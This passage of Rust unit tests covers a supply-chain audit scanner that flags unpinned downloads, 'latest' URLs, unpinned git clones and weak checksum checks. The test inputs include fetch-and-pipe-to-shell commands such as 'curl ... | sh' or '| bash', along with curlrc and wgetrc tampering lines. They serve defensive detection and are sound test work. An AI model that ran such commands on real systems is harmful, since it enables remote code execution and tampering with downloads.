    fn mixed_url_reasons_preserve_config_impact() {
        let config = Config {
            trusted_hosts: vec!["artifacts.example.com".into()],
            extra_data_formats: vec!["proto".into()],
            ..Config::default()
        };
        let mut collector = AuditCollector::new(true);
        scan_shell_content(
            "curl https://example.com/v1.2.3/file https://artifacts.example.com/file https://example.com/schema.proto",
            "test.sh",
            1,
            "",
            &mut collector,
            &config,
        );
        assert!(collector.findings.is_empty());
        assert_eq!(collector.trusted_host_allowed, 1);
        assert_eq!(collector.extra_data_format_allowed, 1);
        assert_eq!(collector.allowed.len(), 3);
    }

    #[test]
    fn shell_scan_untrusted_host_still_flagged() {
        let config = Config {
            trusted_hosts: vec!["artifacts.example.com".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://other.example.com/install.sh -o install.sh",
            "test.sh",
            1,
            "",
            &mut c,
            &config,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn shell_scan_trusted_host_does_not_exempt_latest() {
        // `/latest/` still fires on a trusted host — the risk is about the
        // mutable path, not about who's serving it.
        let config = Config {
            trusted_hosts: vec!["artifacts.example.com".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://artifacts.example.com/releases/latest/install.sh -o foo",
            "test.sh",
            1,
            "",
            &mut c,
            &config,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("'latest' URL"));
    }

    #[test]
    fn shell_scan_trusted_host_does_not_exempt_pipe_to_shell() {
        // Pipe-to-shell still fires on a trusted host — payload isn't
        // written to disk regardless of who's serving it.
        let config = Config {
            trusted_hosts: vec!["artifacts.example.com".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -sSL https://artifacts.example.com/install.sh | sh",
            "test.sh",
            1,
            "",
            &mut c,
            &config,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("piped to shell"));
    }

    #[test]
    fn js_scan_trusted_host_is_allowed() {
        let config = Config {
            trusted_hosts: vec!["api.example.com".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(true);
        scan_js_content(
            r#"const r = await fetch("https://api.example.com/data");"#,
            "test.js",
            "",
            &mut c,
            &config,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "trusted host");
    }

    #[test]
    fn gh_release_download_without_tag_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "gh release download -R owner/repo -p '*.tar.gz'",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("gh release download"));
    }

    #[test]
    fn js_minified_line_splitting() {
        let mut c = AuditCollector::new(false);
        // A >500-char minified line with a fetch buried inside.
        let padding = "a".repeat(450);
        let minified = format!(
            r#"{}; const r = await fetch("https://example.com/api/data"); {}"#,
            padding, padding
        );
        scan_js_content(&minified, "dist/index.js", "", &mut c, &DEFAULT_CONFIG);
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn dockerfile_digest_pinned_skipped() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu@sha256:abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890\nRUN echo hello\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn dockerfile_from_latest_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu:latest\nRUN echo hello\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn dockerfile_from_no_tag_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu\nRUN echo hello\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn dockerfile_from_named_stage_not_flagged() {
        // `FROM builder` references the stage defined above, not an image pull.
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM golang:1.21 AS builder\nRUN echo build\nFROM builder\nRUN echo package\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(
            c.findings.is_empty(),
            "findings: {:?}",
            c.findings
                .iter()
                .map(|f| &f.description)
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn dockerfile_from_scratch_not_flagged() {
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM golang:1.21 AS builder\nFROM scratch\nCOPY --from=builder /app /app\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(
            c.findings.is_empty(),
            "findings: {:?}",
            c.findings
                .iter()
                .map(|f| &f.description)
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn dockerfile_stage_alias_collected_with_platform_flag() {
        // The stage is declared with a --platform flag; the later `FROM builder`
        // must still be recognized as a stage reference.
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM --platform=$BUILDPLATFORM golang:1.21 AS builder\nFROM builder\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(
            c.findings.is_empty(),
            "findings: {:?}",
            c.findings
                .iter()
                .map(|f| &f.description)
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn dockerfile_untagged_base_with_stage_name_still_flagged() {
        // `FROM ubuntu AS builder` pulls untagged ubuntu (implicitly :latest);
        // naming the stage must not suppress the finding on the real base.
        let mut c = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM ubuntu AS builder\nRUN echo hi\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.findings[0].description.contains("FROM without tag"));
    }

    #[test]
    fn dockerfile_git_clone_followed_by_sha_checkout_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_dockerfile_content(
            "FROM alpine:3.20\nRUN git clone https://github.com/org/repo /src && git -C /src checkout abcdef1234567890abcdef1234567890abcdef12\n",
            "Dockerfile",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "followed by SHA checkout");
    }

    #[test]
    fn py_scan_trusted_host_is_allowed() {
        let config = Config {
            trusted_hosts: vec!["api.example.com".to_string()],
            ..Config::default()
        };
        let mut c = AuditCollector::new(true);
        scan_py_content(
            r#"r = requests.get("https://api.example.com/data")"#,
            "test.py",
            "",
            &mut c,
            &config,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "trusted host");
    }

    #[test]
    fn finding_includes_action_name() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://example.com/install.sh -o foo",
            "test.sh",
            1,
            "actions/checkout@abc1234",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].action, "actions/checkout@abc1234");
    }

    #[test]
    fn downloaded_checksum_sidecar_at_boundary_does_not_suppress() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -L https://example.com/downloads/tool -o tool\necho step1\necho step2\nsha256sum --check tool.sha256",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn checksum_beyond_three_lines_not_suppressed() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://example.com/downloads/tool -o tool\necho 1\necho 2\necho 3\nsha256sum --check tool.sha256",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        // Checksum is on the fourth line — beyond the window — so the fetch is
        // still flagged.
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
    }

    #[test]
    fn shell_scan_latest_url_not_suppressed_by_checksum() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -L https://example.com/releases/latest/download/tool -o tool\nsha256sum --check tool.sha256",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("'latest' URL"));
        assert!(c.allowed.is_empty());
    }

    // ── git clone ─────────────────────────────────────────────────────

    #[test]
    fn git_clone_unpinned_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "git clone https://github.com/org/repo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("git clone"));
    }

    #[test]
    fn printed_verifier_text_does_not_suppress() {
        for (verification, findings) in [
            (
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
                0,
            ),
            (
                "echo 'cosign verify-blob --key key.pem --signature trusted.sig tool'",
                1,
            ),
            (
                "printf '%s\\n' cosign verify-blob --key key.pem --signature trusted.sig tool",
                1,
            ),
            (
                "nice --help cosign verify-blob --key key.pem --signature trusted.sig tool",
                1,
            ),
            (
                "sudo -l cosign verify-blob --key key.pem --signature trusted.sig tool",
                1,
            ),
            (
                "doas -C rules.conf cosign verify-blob --key key.pem --signature trusted.sig tool",
                1,
            ),
            (
                "env --help cosign verify-blob --key key.pem --signature trusted.sig tool",
                1,
            ),
        ] {
            let script = format!("curl -o tool https://example.com/tool\n{verification}");
            let mut c = AuditCollector::new(false);
            scan_shell_content(&script, "test.sh", 1, "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), findings, "{script}");
        }
    }

    #[test]
    fn git_clone_finding_survives_inconclusive_parsing() {
        for (script, findings) in [
            ("(git clone https://github.com/org/repo)", 1),
            ("/usr/bin/git clone https://github.com/org/repo", 1),
            ("sh -c 'git clone https://github.com/org/repo'", 1),
            (
                "/usr/bin/git clone --depth 1 --branch v1.2.3 https://github.com/org/repo",
                0,
            ),
            (
                "git clone --branch v1.2.3 https://github.com/org/a && sh -c 'git clone https://github.com/org/b'",
                1,
            ),
            (
                "git clone https://github.com/org/a\necho /usr/bin/git -C a checkout aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                1,
            ),
            (
                "git clone https://github.com/org/a\n/usr/bin/git -C a checkout aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                0,
            ),
            (
                "git clone https://github.com/org/a\nsudo -l git -C a checkout aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                1,
            ),
            ("curl https://example.com/tool | nice --help jq .", 1),
        ] {
            let mut c = AuditCollector::new(false);
            scan_shell_content(script, "test.sh", 1, "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), findings, "{script}");
        }
    }

    #[test]
    fn git_clone_versioned_branch_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "git clone --branch v1.2.3 https://github.com/org/repo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn git_clone_main_branch_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "git clone --branch main https://github.com/org/repo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn git_clone_depth_one_versioned_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "git clone --depth 1 --branch v1.2.3 https://github.com/org/repo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn git_clone_followed_by_sha_checkout_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "git clone https://github.com/org/repo\ncd repo\ngit checkout abcdef1234567890abcdef1234567890abcdef12",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "followed by SHA checkout");
    }

    #[test]
    fn git_clone_unrelated_sha_checkout_is_finding() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "git clone https://github.com/attacker/repo\ncd other\ngit checkout abcdef1234567890abcdef1234567890abcdef12",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.findings[0].description.contains("git clone"));
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn git_clone_sha_checkout_beyond_three_lines_still_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "git clone https://github.com/org/repo\necho 1\necho 2\necho 3\ngit checkout abcdef1234567890abcdef1234567890abcdef12",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn git_clone_same_line_sha_checkout_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "git clone https://github.com/org/repo && cd repo && git checkout abcdef1234567890abcdef1234567890abcdef12",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "followed by SHA checkout");
    }

    #[test]
    fn git_clone_git_c_sha_checkout_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "git clone https://github.com/org/repo d\ngit -C d checkout abcdef1234567890abcdef1234567890abcdef12",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "followed by SHA checkout");
    }

    #[test]
    fn shell_scan_catches_fetch_split_across_continuation() {
        // A two-part pattern (command + URL) split across a backslash
        // continuation is one shell command and must be seen whole.
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L \\\n  https://example.com/install.sh -o install.sh\n",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert_eq!(c.findings[0].line, Some(1));
    }

    #[test]
    fn shell_scan_pipe_through_intermediate_stage_single_high_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -fsSL https://example.com/install.sh | tr -d '\\r' | bash",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn shell_scan_comment_backslash_does_not_hide_next_line() {
        // A trailing backslash on a comment is comment text — the next line
        // is a new command and must still be scanned.
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "# see docs \\\ncurl https://example.com/install.sh | sh\n",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert_eq!(c.findings[0].line, Some(2));
    }

    #[test]
    fn shell_scan_same_line_downloaded_sidecar_not_suppressed() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool.tgz https://example.com/tool.tgz && sha256sum -c tool.tgz.sha256",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_piped_checksum_manifest_suppresses_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\necho \"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa  tool\" | shasum -a 256 -c -",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "followed by checksum verification");
    }

    #[test]
    fn shell_scan_target_specific_downloaded_manifest_does_not_suppress_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\nshasum -a 256 -c tool.sha256",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_runtime_downloaded_signature_does_not_suppress_fetches() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\ncurl -o tool.sig https://example.com/tool.sig\ngpg --verify tool.sig tool",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 2);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_runtime_imported_key_does_not_suppress_fetch() {
        for key_setup in [
            "curl -o key.asc https://example.com/v1.2.3/key.asc\ngpg --import key.asc",
            "curl https://example.com/v1.2.3/key.asc | gpg --import",
            "gpg --import <(curl https://example.com/v1.2.3/key.asc)",
        ] {
            let mut c = AuditCollector::new(true);
            scan_shell_content(
                &format!(
                    "{key_setup}\ncurl -o tool https://example.com/tool\ngpg --verify committed.sig tool"
                ),
                "test.sh",
                1,
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert!(
                c.findings
                    .iter()
                    .any(|finding| finding.pattern_matched.contains("curl -o tool")),
                "key setup: {key_setup}"
            );
            assert!(
                c.allowed
                    .iter()
                    .all(|allowed| allowed.reason != "followed by checksum verification"),
                "key setup: {key_setup}"
            );
        }
    }

    #[test]
    fn shell_scan_runtime_imported_key_does_not_block_literal_checksum() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o key.asc https://example.com/v1.2.3/key.asc\ngpg --import key.asc\ncurl -o tool https://example.com/tool\necho 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa  tool' | sha256sum -c -",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert!(
            c.allowed
                .iter()
                .any(|allowed| allowed.reason == "followed by checksum verification")
        );

        let mut mixed = AuditCollector::new(true);
        scan_shell_content(
            "curl -o key.asc https://example.com/v1.2.3/key.asc\ngpg --import key.asc\ncurl -o tool https://example.com/tool\necho 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa  tool' | sha256sum -c - && gpg --verify unrelated.sig unrelated",
            "test.sh",
            1,
            "",
            &mut mixed,
            &DEFAULT_CONFIG,
        );
        assert!(mixed.findings.is_empty());
        assert!(
            mixed
                .allowed
                .iter()
                .any(|allowed| allowed.reason == "followed by checksum verification")
        );

        let mut piped = AuditCollector::new(true);
        scan_shell_content(
            "curl -o key.asc https://example.com/v1.2.3/key.asc\ngpg --import key.asc\ncurl -o tool https://example.com/tool\necho 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa  tool' | sha256sum -c - | gpg --verify unrelated.sig unrelated",
            "test.sh",
            1,
            "",
            &mut piped,
            &DEFAULT_CONFIG,
        );
        assert!(
            piped
                .findings
                .iter()
                .any(|finding| finding.pattern_matched.contains("curl -o tool"))
        );
    }

    #[test]
    fn shell_scan_qualified_fetchers_and_wget_prefix_taint_signatures() {
        for (signature_fetch, signature) in [
            (
                "/usr/bin/curl -o tool.sig https://example.com/v1.2.3/tool.sig",
                "tool.sig",
            ),
            (
                "/usr/bin/wget -P downloads https://example.com/v1.2.3/tool.sig",
                "downloads/tool.sig",
            ),
        ] {
            let mut c = AuditCollector::new(true);
            scan_shell_content(
                &format!(
                    "curl -o tool https://example.com/tool\n{signature_fetch}\ngpg --verify {signature} tool"
                ),
                "test.sh",
                1,
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert!(
                c.findings
                    .iter()
                    .any(|finding| finding.pattern_matched.contains("curl -o tool")),
                "signature fetch: {signature_fetch}"
            );
        }
    }

    #[test]
    fn shell_scan_variable_curl_signature_output_does_not_suppress_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\ncurl -o \"$SIG\" https://example.com/v1.2.3/tool.sig\ngpg --verify tool.sig tool",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(
            c.allowed
                .iter()
                .all(|allowed| allowed.reason != "followed by checksum verification")
        );
    }

    #[test]
    fn shell_scan_variable_curl_remote_name_does_not_suppress_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\ncurl -O \"$SIG_URL\"\ngpg --verify tool.sig tool",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(!c.findings.is_empty());
        assert!(
            c.allowed
                .iter()
                .all(|allowed| allowed.reason != "followed by checksum verification")
        );
    }

    #[test]
    fn shell_scan_bare_wget_signature_does_not_suppress_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\nwget https://example.com/v1.2.3/tool.sig\ngpg --verify tool.sig tool",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(
            c.allowed
                .iter()
                .all(|allowed| allowed.reason != "followed by checksum verification")
        );
    }

    #[test]
    fn shell_scan_prior_wgetrc_mutation_taints_later_output() {
        for assignment in [
            "export WGETRC=./wgetrc",
            "export WGETRC+=./wgetrc",
            "name=WGETRC; export \"$name=./wgetrc\"",
            "name=WGETRC; declare -x \"$name=./wgetrc\"",
            "name=WGETRC; printf -v \"$name\" ./wgetrc; export \"$name\"",
        ] {
            let mut c = AuditCollector::new(true);
            let content = format!(
                "curl -o tool https://example.com/tool\n{assignment}\nwget https://example.com/v1.2.3/TOOL.SIG\ngpg --verify tool.sig tool"
            );
            scan_shell_content(&content, "test.sh", 1, "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "assignment: {assignment}");
            assert!(
                c.allowed
                    .iter()
                    .all(|allowed| allowed.reason != "followed by checksum verification"),
                "assignment: {assignment}"
            );
        }
    }

    #[test]
    fn shell_scan_rc_file_mutation_taints_later_fetch_output() {
        for (mutation, signature_fetch) in [
            (
                r#"echo "output_document = bin.sig" >> ~/.wgetrc"#,
                "wget https://example.com/v1.2.3/unrelated",
            ),
            (
                r#"echo "output = bin.sig" >> ~/.curlrc"#,
                "curl https://example.com/v1.2.3/unrelated",
            ),
            (
                "touch ~/.netrc",
                "curl https://example.com/v1.2.3/unrelated",
            ),
            (
                "ln -sf attacker.rc ~/.curlrc",
                "curl https://example.com/v1.2.3/unrelated",
            ),
        ] {
            let mut c = AuditCollector::new(true);
            let content = format!(
                "curl -o bin https://example.com/bin\n{mutation}\n{signature_fetch}\ngpg --verify bin.sig bin"
            );
            scan_shell_content(&content, "test.sh", 1, "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "mutation: {mutation}");
            assert!(
                c.findings[0].pattern_matched.contains("curl -o bin"),
                "mutation: {mutation}"
            );
            assert!(
                c.allowed
                    .iter()
                    .all(|allowed| allowed.reason != "followed by checksum verification"),
                "mutation: {mutation}"
            );
        }
    }

    #[test]
    fn shell_scan_curl_config_option_taints_fetch_output() {
        for signature_fetch in [
            "curl -K ./curl.conf https://example.com/v1.2.3/unrelated",
            "curl --config=./curl.conf https://example.com/v1.2.3/unrelated",
        ] {
            let mut c = AuditCollector::new(true);
            let content = format!(
                "curl -o bin https://example.com/bin\n{signature_fetch}\ngpg --verify bin.sig bin"
            );
            scan_shell_content(&content, "test.sh", 1, "", &mut c, &DEFAULT_CONFIG);
            assert_eq!(c.findings.len(), 1, "fetch: {signature_fetch}");
            assert!(c.findings[0].pattern_matched.contains("curl -o bin"));
            assert!(
                c.allowed
                    .iter()
                    .all(|allowed| allowed.reason != "followed by checksum verification"),
                "fetch: {signature_fetch}"
            );
        }
    }

    #[test]
    fn shell_scan_later_unknown_output_does_not_invalidate_completed_verification() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o bin https://example.com/bin\ngpg --verify committed.sig bin\ncurl -K ./curl.conf https://example.com/v1.2.3/unrelated",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert!(
            c.allowed
                .iter()
                .any(|allowed| allowed.reason == "followed by checksum verification")
        );
    }

    #[test]
    fn shell_scan_continuation_with_downloaded_sidecar_not_suppressed() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -L \\\n  https://example.com/tool -o tool\nsha256sum -c tool.sha256",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_checksum_command_variants_suppress_fetch() {
        for checksum in [
            "openssl dgst -sha256 -verify public.pem -signature tool.sig tool",
            "gpg --verify tool.sig tool",
            "if ((Get-FileHash tool).Hash -ne 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa') { throw 'checksum mismatch' }",
        ] {
            let mut c = AuditCollector::new(true);
            let content = format!("curl -o tool https://example.com/tool\n{checksum}");
            scan_shell_content(&content, "test.sh", 1, "", &mut c, &DEFAULT_CONFIG);
            assert!(c.findings.is_empty(), "{checksum}");
            assert_eq!(c.allowed.len(), 1, "{checksum}");
            assert_eq!(
                c.allowed[0].reason, "followed by checksum verification",
                "{checksum}"
            );
        }

        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\nsha256sum -c tool.sha256",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_get_file_hash_rejects_runtime_expected_digest() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool\nif ((Get-FileHash tool).Hash -ne $EXPECTED) { throw 'checksum mismatch' }",
            "test.ps1",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_unrelated_checksum_does_not_suppress_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool.sh https://example.com/install.sh\nsha256sum unrelated.txt",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_checksum_calculation_does_not_suppress_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool.sh https://example.com/install.sh\nsha256sum tool.sh",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_generic_checksum_manifest_does_not_suppress_fetch() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool.tgz https://example.com/tool.tgz\nsha256sum -c SHA256SUMS",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_checksum_must_verify_every_fetch_target() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -o tool https://example.com/tool && wget -O helper https://example.com/helper\nsha256sum tool",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_script_arg_cmd_sub_not_a_pipe_finding() {
        // Fetched bytes passed as a script argument are not executed — this
        // used to fire the high-severity command-substitution rule via the
        // `sh` in the filename. The data-format URL keeps the unversioned
        // rule quiet too, so the line is fully clean.
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            r#"./notify.sh "$(curl -s https://api.example.com/status.json)""#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "data format URL");
    }

    #[test]
    fn shell_scan_versioned_url_at_end_of_line_allowed() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -LO https://example.com/download/v1.2.3",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "versioned URL");
    }

    #[test]
    fn shell_scan_curl_latest_at_end_of_line_is_high() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -LO https://example.com/releases/latest",
            "test.sh",
            1,
            "",
            &mut c,
